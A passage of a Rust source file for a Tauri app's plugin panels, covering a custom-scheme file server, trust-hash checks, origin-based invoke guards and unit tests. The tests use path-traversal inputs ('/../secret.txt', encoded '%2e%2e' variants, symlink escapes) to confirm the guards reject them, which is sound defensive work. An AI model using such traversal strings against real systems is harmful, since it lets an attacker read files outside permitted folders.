        .unwrap_or_else(|| format!("{PANEL_PREFIX}{}", window.label()))
}

/// A panel webview may keep serving a new panel only for the same plugin
/// (same folder and host); anything else gets a fresh webview.
fn same_panel_identity(a: &PanelEntry, b: &PanelEntry) -> bool {
    a.plugin_id == b.plugin_id
        && a.plugin_dir == b.plugin_dir
        && a.host == b.host
        && a.connect == b.connect
}

fn panel_host(plugin_id: &str, project: Option<&Path>) -> String {
    let scope = match project {
        Some(p) => {
            let digest = Sha256::digest(path_key(p).as_bytes());
            digest.iter().take(4).map(|b| format!("{b:02x}")).collect::<String>()
        }
        None => "user".into(),
    };
    format!("{plugin_id}-{scope}")
}

fn percent_decode(raw: &str) -> Option<String> {
    let bytes = raw.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' {
            let hex = std::str::from_utf8(bytes.get(i + 1..i + 3)?).ok()?;
            out.push(u8::from_str_radix(hex, 16).ok()?);
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8(out).ok()
}

fn content_type(path: &Path) -> &'static str {
    match path.extension().and_then(|e| e.to_str()).map(str::to_ascii_lowercase).as_deref() {
        Some("html" | "htm") => "text/html; charset=utf-8",
        Some("js" | "mjs") => "text/javascript; charset=utf-8",
        Some("css") => "text/css; charset=utf-8",
        Some("json") => "application/json",
        Some("svg") => "image/svg+xml",
        Some("png") => "image/png",
        Some("jpg" | "jpeg") => "image/jpeg",
        Some("gif") => "image/gif",
        Some("webp") => "image/webp",
        Some("woff2") => "font/woff2",
        Some("woff") => "font/woff",
        Some("txt" | "md") => "text/plain; charset=utf-8",
        _ => "application/octet-stream",
    }
}

/// Resolves a request path for a panel: `/` is the entry; anything else must
/// resolve inside the plugin dir.
pub(crate) fn panel_file(plugin_dir: &Path, entry: &str, request_path: &str) -> Result<PathBuf, String> {
    let decoded = percent_decode(request_path).ok_or("bad path")?;
    let rel = decoded.trim_start_matches('/');
    resolve_inside(plugin_dir, if rel.is_empty() { entry } else { rel })
}

/// `antepanel:` handler. Serves only for the webview it was opened in.
fn panel_trusted<R: Runtime>(app: &AppHandle<R>, entry: &PanelEntry) -> bool {
    app.path().app_data_dir().is_ok_and(|data| panel_active(&Paths::under(&data), entry))
}

/// Whether the plugin that `entry` was opened for is still on and trusted as its files are now.
fn panel_active(paths: &Paths, entry: &PanelEntry) -> bool {
    let state = PluginState::load(&paths.state_file);
    discover(entry.project_root.as_deref(), &paths.user_root).iter().any(|plugin| plugin.id == entry.plugin_id && plugin.dir == entry.plugin_dir && state.is_active(plugin))
}

pub(crate) fn serve_panel<R: Runtime>(
    app: &AppHandle<R>,
    webview_label: &str,
    request: &tauri::http::Request<Vec<u8>>,
) -> tauri::http::Response<Vec<u8>> {
    let deny = |status: u16| {
        tauri::http::Response::builder()
            .status(status)
            .header("Content-Type", "text/plain")
            .body(Vec::new())
            .unwrap_or_default()
    };
    if request.method() != tauri::http::Method::GET {
        return deny(405);
    }
    let Some(service) = app.try_state::<PluginService>() else { return deny(404) };
    let Some(entry) = service.panels.lock().unwrap().get(webview_label).cloned() else {
        return deny(403);
    };
    // L9 (known limitation): on Windows WebView2 serves every custom scheme as
    // `http://<scheme>.localhost`, so all plugin panels share the one origin
    // `http://antepanel.localhost` and therefore its web storage (localStorage,
    // IndexedDB, cookies). Files are still served only from the panel's own
    // plugin (looked up by webview label) and the bridge still only reaches
    // that plugin, but panels of different plugins can read each other's
    // storage there. The per-plugin host check below cannot apply.
    #[cfg(not(windows))]
    if request.uri().host() != Some(entry.host.as_str()) {
        return deny(403);
    }
    // Its files can have changed since they were trusted, before this page was opened or while it is.
    if !panel_trusted(app, &entry) {
        return tauri::http::Response::builder()
            .status(403)
            .header("Content-Type", "text/plain; charset=utf-8")
            .header("Cache-Control", "no-store")
            .body("This plugin is off, or its files changed since you trusted it. Look at it in Settings › Plugins.".into())
            .unwrap_or_default();
    }
    let file = match panel_file(&entry.plugin_dir, &entry.entry, request.uri().path()) {
        Ok(file) => file,
        Err(_) => return deny(404),
    };
    if std::fs::metadata(&file).is_ok_and(|m| m.len() > 20 * 1024 * 1024) {
        return deny(413);
    }
    let Ok(body) = std::fs::read(&file) else { return deny(404) };
    tauri::http::Response::builder()
        .status(200)
        .header("Content-Type", content_type(&file))
        .header("Content-Security-Policy", panel_csp(&entry.connect))
        .header("X-Content-Type-Options", "nosniff")
        .header("Cache-Control", "no-store")
        .body(body)
        .unwrap_or_default()
}

#[derive(Deserialize, Clone, Copy, Debug)]
pub struct Bounds {
    pub x: f64,
    pub y: f64,
    pub w: f64,
    pub h: f64,
}

fn rect(bounds: Bounds) -> Rect {
    Rect {
        position: LogicalPosition::new(bounds.x.max(0.0), bounds.y.max(0.0)).into(),
        size: LogicalSize::new(bounds.w.max(1.0), bounds.h.max(1.0)).into(),
    }
}

#[derive(Debug, Clone, Serialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct PanelState {
    pub open: bool,
    pub plugin_id: String,
    pub panel_id: String,
    pub title: String,
}

fn allowed_panel_url(url: &url::Url, host: &str) -> bool {
    (url.scheme() == PANEL_SCHEME && url.host_str() == Some(host))
        || (cfg!(windows) && url.host_str() == Some("antepanel.localhost"))
        || url.as_str() == "about:blank"
}

#[allow(clippy::too_many_arguments)]
#[tauri::command]
pub async fn plugin_panel_open(
    window: Window,
    app: AppHandle,
    cwd: Option<String>,
    plugin_id: String,
    panel_id: String,
    session_id: Option<String>,
    bounds: Bounds,
) -> Result<PanelState, String> {
    let project = project_of(cwd.as_deref());
    watch(&app, project.as_deref());
    let paths = paths(&app)?;
    let state = PluginState::load(&paths.state_file);
    let plugin = find(&app, project.as_deref(), &plugin_id)?;
    if !state.is_active(&plugin) {
        return Err(format!("Plugin \"{plugin_id}\" is not trusted and enabled"));
    }
    let loaded = plugin.loaded.as_ref().map_err(|e| e.clone())?;
    let panel = loaded
        .manifest
        .panels
        .iter()
        .find(|p| p.id == panel_id)
        .ok_or_else(|| format!("Plugin \"{plugin_id}\" has no panel \"{panel_id}\""))?;
    let Some(panel_entry) = panel.entry.as_deref() else {
        return Err(format!(
            "Panel \"{panel_id}\" shows a service: open it with plugins.openPanel (it starts the server and uses the preview pane)"
        ));
    };
    let host = panel_host(&plugin_id, project.as_deref().filter(|_| plugin.scope == Scope::Project));
    let entry = PanelEntry {
        plugin_id: plugin_id.clone(),
        panel_id: panel_id.clone(),
        title: panel.title.clone(),
        plugin_dir: plugin.dir.clone(),
        entry: panel_entry.trim_start_matches("./").to_string(),
        project_root: project.clone(),
        session_id,
        host: host.clone(),
        connect: panel.connect.clone(),
    };
    let url = if cfg!(windows) {
        format!("http://{PANEL_SCHEME}.localhost/{}", entry.entry)
    } else {
        format!("{PANEL_SCHEME}://{host}/{}", entry.entry)
    };
    let url = url::Url::parse(&url).map_err(|e| e.to_string())?;
    let service = app.state::<PluginService>();
    let result = PanelState {
        open: true,
        plugin_id,
        panel_id,
        title: entry.title.clone(),
    };
    let previous = service.current_panel.lock().unwrap().get(window.label()).cloned();
    if let Some(previous) = previous {
        let reusable = service
            .panels
            .lock()
            .unwrap()
            .get(&previous)
            .is_some_and(|old| same_panel_identity(old, &entry));
        match app.get_webview(&previous) {
            Some(existing) if reusable => {
                service.panels.lock().unwrap().insert(previous.clone(), entry.clone());
                existing.set_bounds(rect(bounds)).map_err(|e| e.to_string())?;
                existing.navigate(url).map_err(|e| e.to_string())?;
                return Ok(result);
            }
            Some(existing) => {
                // Another plugin's page: forget it first (its bridge calls now
                // fail with "Not a plugin panel"), then close it.
                service.panels.lock().unwrap().remove(&previous);
                let _ = existing.close();
            }
            None => {
                service.panels.lock().unwrap().remove(&previous);
            }
        }
        service.current_panel.lock().unwrap().remove(window.label());
    }
    let label = format!(
        "{PANEL_PREFIX}{}-{}",
        window.label(),
        PANEL_NONCE.fetch_add(1, Ordering::SeqCst)
    );
    service.panels.lock().unwrap().insert(label.clone(), entry.clone());
    service
        .current_panel
        .lock()
        .unwrap()
        .insert(window.label().to_string(), label.clone());
    let nav_app = app.clone();
    let nav_label = label.clone();
    let builder = WebviewBuilder::new(label.clone(), WebviewUrl::CustomProtocol(url))
        .initialization_script(BRIDGE_SCRIPT)
        .on_navigation(move |url| {
            let host = nav_app
                .state::<PluginService>()
                .panels
                .lock()
                .unwrap()
                .get(&nav_label)
                .map(|e| e.host.clone());
            host.is_some_and(|h| allowed_panel_url(url, &h))
        })
        .on_new_window(|_, _| NewWindowResponse::Deny);
    let b = rect(bounds);
    if let Err(error) = window.add_child(builder, b.position, b.size) {
        service.panels.lock().unwrap().remove(&label);
        service.current_panel.lock().unwrap().remove(window.label());
        return Err(error.to_string());
    }
    Ok(result)
}

#[tauri::command]
pub async fn plugin_panel_set_bounds(window: Window, bounds: Bounds) -> Result<(), String> {
    let Some(webview) = window.app_handle().get_webview(&panel_label(&window)) else { return Ok(()) };
    webview.set_bounds(rect(bounds)).map_err(|e| e.to_string())
}

#[tauri::command]
pub async fn plugin_panel_set_visible(window: Window, visible: bool) -> Result<(), String> {
    let Some(webview) = window.app_handle().get_webview(&panel_label(&window)) else { return Ok(()) };
    if visible { webview.show() } else { webview.hide() }.map_err(|e| e.to_string())
}

#[tauri::command]
pub async fn plugin_panel_close(window: Window, service: State<'_, PluginService>) -> Result<(), String> {
    let label = panel_label(&window);
    if let Some(webview) = window.app_handle().get_webview(&label) {
        webview.close().map_err(|e| e.to_string())?;
    }
    service.panels.lock().unwrap().remove(&label);
    service.current_panel.lock().unwrap().remove(window.label());
    let _ = window.app_handle().emit_to(window.label(), PANEL_EVENT, PanelState::default());
    Ok(())
}

/// The dock's Refresh button: fires `subscribe('refresh')` in the panel.
#[tauri::command]
pub async fn plugin_panel_refresh(window: Window) -> Result<(), String> {
    let Some(webview) = window.app_handle().get_webview(&panel_label(&window)) else { return Ok(()) };
    webview
        .eval(PANEL_REFRESH_JS)
        .map_err(|e| e.to_string())
}

/// Keeps `context().sessionId` current as the user switches sessions.
#[tauri::command]
pub fn plugin_panel_set_session(
    window: Window,
    service: State<'_, PluginService>,
    session_id: Option<String>,
) {
    if let Some(entry) = service.panels.lock().unwrap().get_mut(&panel_label(&window)) {
        entry.session_id = session_id;
    }
}

/// Bridge: the calling panel's own plugin only — the plugin id comes from the
/// webview's label, never from the page.
#[tauri::command]
pub async fn plugin_panel_call(
    webview: Webview,
    app: AppHandle,
    command: String,
    input: Option<Value>,
) -> Result<Value, String> {
    let entry = app
        .state::<PluginService>()
        .panels
        .lock()
        .unwrap()
        .get(webview.label())
        .cloned()
        .ok_or("Not a plugin panel")?;
    if command.contains('.') {
        return Err("Panels call their own plugin's commands by bare name".into());
    }
    let paths = paths(&app)?;
    tauri::async_runtime::spawn_blocking(move || {
        run_plugin_command(
            &paths,
            entry.project_root.as_deref(),
            &entry.plugin_id,
            &command,
            &input.unwrap_or_else(|| json!({})),
            "panel",
            Some(crate::harness::gui_search_path()),
        )
    })
    .await
    .map_err(|e| e.to_string())?
}

#[tauri::command]
pub fn plugin_panel_context(webview: Webview, service: State<'_, PluginService>) -> Result<Value, String> {
    let panels = service.panels.lock().unwrap();
    let entry = panels.get(webview.label()).ok_or("Not a plugin panel")?;
    Ok(json!({
        "pluginId": entry.plugin_id,
        "panelId": entry.panel_id,
        "projectRoot": entry.project_root.as_deref().map(path_key),
        "sessionId": entry.session_id,
    }))
}

// ---------------------------------------------------------------------------
// Tests

#[cfg(test)]
mod tests {
    use super::*;

    struct Tmp(PathBuf);
    impl Drop for Tmp {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }
    fn tmp(label: &str) -> Tmp {
        let dir = std::env::temp_dir().join(format!("ante-plugins-{label}-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        Tmp(std::fs::canonicalize(&dir).unwrap())
    }

    fn write(path: &Path, text: &str, exec: bool) {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
        #[cfg(unix)]
        if exec {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let _ = exec;
    }

    fn plugin_dir(root: &Path, id: &str, manifest: Value) -> PathBuf {
        let dir = root.join(id);
        write(&dir.join("bin/run"), "#!/bin/sh\ncat\n", true);
        write(&dir.join(MANIFEST), &manifest.to_string(), false);
        dir
    }

    fn basic(id: &str) -> Value {
        json!({
            "schemaVersion": 1, "id": id, "name": "Hello",
            "commands": [{ "name": "echo", "summary": "Echo.", "run": "bin/run" }]
        })
    }

    fn load(dir: &Path) -> Result<Loaded, String> {
        let raw = std::fs::read(dir.join(MANIFEST)).unwrap();
        let name = dir.file_name().unwrap().to_str().unwrap().to_string();
        parse_manifest(&raw, &std::fs::canonicalize(dir).unwrap(), &name)
    }

    /// The time of modification can be set back by whoever changes a file.
    #[cfg(unix)]
    #[test]
    fn a_changed_file_with_its_old_time_and_size_needs_trust_again() {
        let dir = tempfile::tempdir().unwrap();
        let script = dir.path().join("run.sh");
        std::fs::write(&script, "echo a").unwrap();
        let time = std::fs::metadata(&script).unwrap().modified().unwrap();
        let before = trust_hash(b"{}", dir.path()).unwrap();
        assert_eq!(trust_hash(b"{}", dir.path()).unwrap(), before);
        std::fs::write(&script, "echo b").unwrap();
        std::fs::File::options().write(true).open(&script).unwrap().set_modified(time).unwrap();
        assert_ne!(trust_hash(b"{}", dir.path()).unwrap(), before);
    }

    #[test]
    fn valid_manifest_loads() {
        let t = tmp("valid");
        let dir = plugin_dir(&t.0, "hello", basic("hello"));
        let loaded = load(&dir).unwrap();
        assert_eq!(loaded.manifest.commands[0].input_schema, json!({"type": "object"}));
        assert_eq!(loaded.hash.len(), 64);
    }

    #[test]
    fn manifest_rejections() {
        let t = tmp("reject");
        let cases: Vec<(Value, &str)> = vec![
            (json!({"id":"hello","name":"x"}), "schemaVersion is missing"),
            (json!({"schemaVersion":3,"id":"hello","name":"x"}), "Unsupported schemaVersion 3"),
            (json!({"schemaVersion":2,"id":"hello","name":"x"}), "schemaVersion 2 needs an extension block"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","extra":true}), "unknown field"),
            (json!({"schemaVersion":1,"id":"Hello","name":"x"}), "must match"),
            (json!({"schemaVersion":1,"id":"other","name":"x"}), "folder name"),
            (json!({"schemaVersion":1,"id":"hello","name":" "}), "name is empty"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","commands":[{"name":"a","summary":"s","run":"bin/run","bogus":1}]}), "unknown field"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","commands":[{"name":"a","summary":"s","run":"bin/run"},{"name":"a","summary":"s","run":"bin/run"}]}), "listed twice"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","commands":[{"name":"a","summary":"s","run":"bin/run","inputSchema":{"type":"string"}}]}), "inputSchema"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","commands":[{"name":"a","summary":"s","run":"bin/run","timeoutSec":0}]}), "timeoutSec"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","commands":[{"name":"a","summary":"s","run":"bin/missing"}]}), "not found"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","commands":[{"name":"a","summary":"s","run":"bin/run"}],"schedules":[{"cron":"* * *","command":"a"}]}), "5 fields"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","commands":[{"name":"a","summary":"s","run":"bin/run"}],"schedules":[{"cron":"* * * * *","command":"b"}]}), "no command named"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","schedules":[{"cron":"* * * * *","command":"a","prompt":"p"}]}), "exactly one"),
            (json!({"schemaVersion":1,"id":"hello","name":"x","panels":[{"id":"p","title":"t","entry":"panel/missing.html"}]}), "not found"),
            (json!("not an object"), "schemaVersion is missing"),
        ];
        for (manifest, expected) in cases {
            let dir = plugin_dir(&t.0, "hello", manifest.clone());
            let error = load(&dir).unwrap_err();
            assert!(error.contains(expected), "{manifest}: {error}");
        }
        let dir = t.0.join("hello");
        std::fs::write(dir.join(MANIFEST), "{ not json").unwrap();
        assert!(load(&dir).unwrap_err().contains("not valid JSON"));
    }

    fn with_menu_bar(menu_bar: Value) -> Value {
        json!({
            "schemaVersion": 1, "id": "hello", "name": "Hello",
            "commands": [{ "name": "echo", "summary": "Echo.", "run": "bin/run" }],
            "panels": [{ "id": "board", "title": "Board", "entry": "panel/index.html" }],
            "menuBar": menu_bar
        })
    }

    fn menu_dir(t: &Tmp, manifest: Value) -> PathBuf {
        let dir = plugin_dir(&t.0, "hello", manifest);
        write(&dir.join("panel/index.html"), "<p>", false);
        dir
    }

    #[test]
    fn menu_bar_items_validate_strictly() {
        let t = tmp("menubar");
        let ok = json!([
            { "id": "run", "title": "Run it", "action": { "command": "echo" } },
            { "id": "board", "title": "Board", "action": { "panel": "board" } },
            { "id": "ask", "title": "Ask", "action": { "prompt": "Summarize." } },
            { "id": "count", "title": "Count", "action": { "command": "echo" },
              "value": { "command": "echo", "intervalSec": 15 } }
        ]);
        let loaded = load(&menu_dir(&t, with_menu_bar(ok))).unwrap();
        assert_eq!(loaded.manifest.menu_bar.len(), 4);
        // No menuBar at all stays valid (schemaVersion is still 1).
        assert!(load(&plugin_dir(&t.0, "hello", basic("hello"))).unwrap().manifest.menu_bar.is_empty());

        let item = |extra: Value| {
            let mut base = json!({ "id": "run", "title": "Run", "action": { "command": "echo" } });
            for (k, v) in extra.as_object().unwrap() {
                base[k] = v.clone();
            }
            json!([base])
        };
        let cases: Vec<(Value, &str)> = vec![
            (item(json!({"id": "Run"})), "id must match"),
            (item(json!({"id": "-run"})), "id must match"),
            (item(json!({"title": " "})), "title is empty"),
            (item(json!({"title": "x".repeat(41)})), "longer than"),
            (item(json!({"action": {"command": "nope"}})), "no command named"),
            (item(json!({"action": {"panel": "nope"}})), "no panel named"),
            (item(json!({"action": {}})), "exactly one"),
            (item(json!({"action": {"command": "echo", "panel": "board"}})), "exactly one"),
            (item(json!({"action": {"prompt": " "}})), "prompt is empty"),
            (item(json!({"action": {"command": "echo", "extra": 1}})), "unknown field"),
            (item(json!({"extra": 1})), "unknown field"),
            (item(json!({"value": {"command": "nope", "intervalSec": 30}})), "value: no command"),
            (item(json!({"value": {"command": "echo", "intervalSec": 14}})), "intervalSec"),
            (item(json!({"value": {"command": "echo", "intervalSec": 86401}})), "intervalSec"),
            (item(json!({"value": {"command": "echo"}})), "intervalSec"),
            (item(json!({"value": {"command": "echo", "intervalSec": 30, "x": 1}})), "unknown field"),
            (json!([
                { "id": "a", "title": "A", "action": { "command": "echo" } },
                { "id": "a", "title": "B", "action": { "command": "echo" } }
            ]), "listed twice"),
            (json!((0..9).map(|i| json!({"id": format!("i{i}"), "title": "T", "action": {"command": "echo"}})).collect::<Vec<_>>()), "more than"),
        ];
        for (menu_bar, expected) in cases {
            let dir = menu_dir(&t, with_menu_bar(menu_bar.clone()));
            let error = load(&dir).unwrap_err();
            assert!(error.contains(expected), "{menu_bar}: {error}");
        }
    }

    #[test]
    fn only_active_plugins_contribute_menu_items() {
        let t = tmp("menucontrib");
        let project = t.0.join("proj");
        let manifest = with_menu_bar(json!([
            { "id": "board", "title": "Board", "action": { "panel": "board" } },
            { "id": "count", "title": "Count", "action": { "command": "echo" },
              "value": { "command": "echo", "intervalSec": 30 } }
        ]));
        let plugin_root = project_plugins_dir(&project);
        let dir = plugin_dir(&plugin_root, "hello", manifest);
        write(&dir.join("panel/index.html"), "<p>", false);
        let plugins = scan_root(&plugin_root, Scope::Project, Some(&project));
        // Untrusted project plugin: nothing.
        let mut state = PluginState::default();
        assert!(contributions_from(&plugins, &state).is_empty());
        // Trusted: namespaced ids, actions and the value command.
        let hash = plugins[0].loaded.as_ref().unwrap().hash.clone();
        state.shown.insert(hash.clone());
        state.trust.entry(path_key(&project)).or_default().insert("hello".into(), hash);
        let items = contributions_from(&plugins, &state);
        let ids: Vec<&str> = items.iter().map(|c| c.item.item_id.as_str()).collect();
        assert_eq!(ids, ["plugin:hello:board", "plugin:hello:count"]);
        assert_eq!(items[0].action, MenuAction::Panel { id: "board".into(), title: "Board".into() });
        assert!(!items[0].item.has_value);
        assert_eq!(items[1].value_command.as_deref(), Some("echo"));
        assert_eq!(items[1].item.interval_sec, 30);
        // Disabled: nothing.
        state.disabled.insert(enable_key(&plugins[0]));
        assert!(contributions_from(&plugins, &state).is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn non_executable_command_is_rejected() {
        let t = tmp("noexec");
        let dir = plugin_dir(&t.0, "hello", basic("hello"));
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(dir.join("bin/run"), std::fs::Permissions::from_mode(0o644)).unwrap();
        assert!(load(&dir).unwrap_err().contains("not executable"));
    }

    #[test]
    fn path_escapes_are_rejected() {
        let t = tmp("escape");
        let outside = t.0.join("outside.sh");
        write(&outside, "#!/bin/sh\n", true);
        let dir = t.0.join("hello");
        std::fs::create_dir_all(&dir).unwrap();
        for bad in ["../outside.sh", "/bin/sh", "bin/../../outside.sh", "", "bin\\run", "./../outside.sh"] {
            assert!(resolve_inside(&dir, bad).is_err(), "{bad} should be rejected");
        }
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(&outside, dir.join("link")).unwrap();
            let error = resolve_inside(&dir, "link").unwrap_err();
            assert!(error.contains("outside"), "{error}");
            std::os::unix::fs::symlink(&t.0, dir.join("up")).unwrap();
            assert!(resolve_inside(&dir, "up/outside.sh").is_err());
        }
        write(&dir.join("ok/file"), "x", false);
        assert!(resolve_inside(&dir, "./ok/file").is_ok());
        assert!(resolve_inside(&dir, "ok").unwrap_err().contains("not a file"));
        // Through the manifest too.
        let manifest = json!({"schemaVersion":1,"id":"hello","name":"x","commands":[{"name":"a","summary":"s","run":"../outside.sh"}]});
        write(&dir.join(MANIFEST), &manifest.to_string(), false);
        assert!(load(&dir).unwrap_err().contains(".."));
    }

    #[test]
    fn panel_requests_stay_inside_the_plugin() {
        let t = tmp("panelpath");
        let dir = t.0.join("hello");
        write(&dir.join("panel/index.html"), "<p>", false);
        write(&t.0.join("secret.txt"), "s", false);
        assert_eq!(
            panel_file(&dir, "panel/index.html", "/").unwrap(),
            dir.join("panel/index.html")
        );
        assert!(panel_file(&dir, "panel/index.html", "/panel/index.html").is_ok());
        assert!(panel_file(&dir, "panel/index.html", "/../secret.txt").is_err());
        assert!(panel_file(&dir, "panel/index.html", "/%2e%2e/secret.txt").is_err());
        assert!(panel_file(&dir, "panel/index.html", "/panel/%2e%2e/%2e%2e/secret.txt").is_err());
    }

    #[test]
    fn panel_guard_allows_only_bridge_commands() {
        assert!(panel_invoke_allowed("main", "plugins_trust"));
        assert!(panel_invoke_allowed("plugin-panel-main", "plugin_panel_call"));
        assert!(panel_invoke_allowed("plugin-panel-main", "plugin_panel_context"));
        assert!(!panel_invoke_allowed("plugin-panel-main", "plugins_trust"));
        assert!(!panel_invoke_allowed("plugin-panel-main", "plugins_run"));
        assert!(!panel_invoke_allowed("plugin-panel-main", "pty_spawn"));
    }

    #[test]
    fn invoke_guard_table() {
        let app = Some("tauri://localhost");
        let dev = Some("http://localhost:1420");
        // Main webview: everything (the ACL decides the rest).
        assert!(invoke_allowed("main", app, "plugins_trust"));
        assert!(invoke_allowed("main", dev, "pty_spawn"));
        assert!(invoke_allowed("main", None, "pty_spawn"));
        // Plugin panels: the two bridge commands only.
        let panel = Some("antepanel://hello-user");
        assert!(invoke_allowed("plugin-panel-main", panel, "plugin_panel_call"));
        assert!(invoke_allowed("plugin-panel-main", panel, "plugin_panel_context"));
        assert!(!invoke_allowed("plugin-panel-main", panel, "plugins_trust"));
        assert!(!invoke_allowed("plugin-panel-main", panel, "preview_open"));
        // Preview pane (external pages): nothing at all.
        let web = Some("https://example.com");
        for command in ["plugin_panel_call", "plugin_panel_context", "pty_spawn", "preview_open", "plugins_trust"] {
            assert!(!invoke_allowed("preview-main", web, command), "{command}");
            assert!(!invoke_allowed("preview-main", None, command), "{command}");
        }
        // HTML artifact frames (anteartifact:, opaque sandbox origin): nothing,
        // even though they live inside the main webview.
        for origin in [
            "null",
            "anteartifact://localhost",
            "ANTEARTIFACT://localhost",
            "http://anteartifact.localhost",
            "https://anteartifact.localhost",
        ] {
            assert!(!invoke_allowed("main", Some(origin), "pty_spawn"), "{origin}");
            assert!(!invoke_allowed("main", Some(origin), "plugin_panel_call"), "{origin}");
        }
    }

    #[test]
    fn discovery_prefers_project_and_reports_errors() {
        let t = tmp("discover");
        let project = t.0.join("proj");
        let user = t.0.join("user");
        plugin_dir(&project_plugins_dir(&project), "hello", basic("hello"));
        plugin_dir(&user, "hello", basic("hello"));
        plugin_dir(&user, "only-user", basic("only-user"));
        std::fs::create_dir_all(user.join("logs")).unwrap();
        std::fs::create_dir_all(user.join("Bad_Name")).unwrap();
        let plugins = discover(Some(&project), &user);
        let ids: Vec<(String, Scope, bool)> =
            plugins.iter().map(|p| (p.id.clone(), p.scope, p.shadowed)).collect();
        assert_eq!(
            ids,
            vec![
                ("hello".into(), Scope::Project, false),
                ("Bad_Name".into(), Scope::User, false),
                ("hello".into(), Scope::User, true),
                ("only-user".into(), Scope::User, false),
            ]
        );
        assert!(plugins[1].loaded.as_ref().unwrap_err().contains("Folder name"));
    }

    #[test]
    fn trust_follows_the_hash() {
        let t = tmp("trust");
        let project = t.0.join("proj");
        let user = t.0.join("user");
        let dir = plugin_dir(&project_plugins_dir(&project), "hello", basic("hello"));
        let mut state = PluginState::default();
        let plugin = discover(Some(&project), &user).remove(0);
        assert!(!state.is_trusted(&plugin) && !state.is_active(&plugin));
        let hash = plugin.loaded.as_ref().unwrap().hash.clone();
        state
            .trust
            .entry(path_key(&project))
            .or_default()
            .insert("hello".into(), hash.clone());
        assert!(state.is_active(&plugin));
        // Editing the executable changes the hash: trust is asked again.
        write(&dir.join("bin/run"), "#!/bin/sh\necho changed\n", true);
        let plugin = discover(Some(&project), &user).remove(0);
        assert_ne!(plugin.loaded.as_ref().unwrap().hash, hash);
        assert!(!state.is_trusted(&plugin));
        assert!(info(&plugin, &state).trust_changed);
        // So does the manifest.
        state.trust.get_mut(&path_key(&project)).unwrap().insert(
            "hello".into(),
            plugin.loaded.as_ref().unwrap().hash.clone(),
        );
        let mut manifest = basic("hello");
        manifest["description"] = json!("new");
        write(&dir.join(MANIFEST), &manifest.to_string(), false);
        let plugin = discover(Some(&project), &user).remove(0);
        assert!(!state.is_trusted(&plugin));
        // Disable wins over trust.
        state.disabled.insert(enable_key(&plugin));
        assert!(!state.is_enabled(&plugin));
    }

    #[test]
    fn a_damaged_state_file_runs_no_plugin_until_the_person_chooses() {
        let t = tmp("damaged-state");
        let user = t.0.join("user");
        for id in ["one", "two"] {
            plugin_dir(&user, id, basic(id));
        }
        let plugins = discover(None, &user);
        let file = user.join("state.json");
        let mut state = PluginState::default();
        state.disabled.insert(enable_key(&plugins[0]));
        state.save(&file).unwrap();
        let mut raw = std::fs::read(&file).unwrap();
        raw.truncate(raw.len() / 2);
        std::fs::write(&file, &raw).unwrap();
        let active = |state: &PluginState| plugins.iter().map(|p| state.is_active(p)).collect::<Vec<_>>();
        let state = PluginState::load(&file);
        assert_eq!(active(&state), [false, false]);
        // The scheduler saves it without being asked.
        state.save(&file).unwrap();
        let mut state = PluginState::load(&file);
        assert_eq!(active(&state), [false, false]);
        assert_eq!(std::fs::read(user.join("state.damaged.json")).unwrap(), raw);
        state.set_enabled(&plugins[1], true);
        state.save(&file).unwrap();
        let mut state = PluginState::load(&file);
        assert_eq!(active(&state), [false, true]);
        // Those of a project that is opened later were not chosen either.
        plugin_dir(&t.0.join("later"), "three", basic("three"));
        let later = scan_root(&t.0.join("later"), Scope::User, None);
        assert_eq!((later.len(), state.is_enabled(&later[0]), state.is_undecided(&later[0])), (1, false, true));
        state.set_enabled(&later[0], true);
        state.set_enabled(&plugins[1], false);
        assert!(state.is_enabled(&later[0]) && !state.is_undecided(&plugins[1]));
        assert_eq!(active(&state), [false, false]);
    }

    #[cfg(unix)]
    #[test]
    fn a_state_file_that_cannot_be_read_or_copied_is_not_replaced() {
        use std::os::unix::fs::PermissionsExt;
        let t = tmp("unreadable-state");
        let file = t.0.join("state.json");
        std::fs::write(&file, "mine").unwrap();
        let mode = |path: &Path, mode| std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
        mode(&file, 0o000);
        mode(&t.0, 0o500);
        let state = PluginState::load(&file);
        mode(&t.0, 0o700);
        assert!(state.paused && state.save(&file).unwrap_err().contains("not saved over"));
        // Only the file: it keeps a second name, and a new one can be written.
        PluginState::load(&file).save(&file).unwrap();
        let kept = t.0.join("state.damaged.json");
        mode(&kept, 0o600);
        assert_eq!(std::fs::read_to_string(kept).unwrap(), "mine");
    }

    #[test]
    fn trust_hash_covers_the_whole_folder() {
        let t = tmp("trusttree");
        let project = t.0.join("proj");
        let user = t.0.join("user");
        let dir = plugin_dir(&project_plugins_dir(&project), "hello", basic("hello"));
        let hash = || discover(Some(&project), &user).remove(0).loaded.unwrap().hash;
        let mut seen = vec![hash()];
        // A script the executable sources, a skill, instructions, a panel file:
        // each change (even same-size edits) is a new hash.
        for (rel, text) in [
            ("lib/helper.py", "print(1)\n"),
            ("lib/helper.py", "print(2)\n"),
            ("skills/x/SKILL.md", "# x\n"),
            ("instructions.md", "Be nice.\n"),
            ("panel/index.html", "<p>"),
        ] {
            write(&dir.join(rel), text, false);
            let next = hash();
            assert!(!seen.contains(&next), "{rel} did not change the hash");
            seen.push(next);
        }
        // The executable bit counts too.
        write(&dir.join("lib/helper.py"), "print(2)\n", true);
        assert!(!seen.contains(&hash()));
        // Finder litter does not.
        let before = hash();
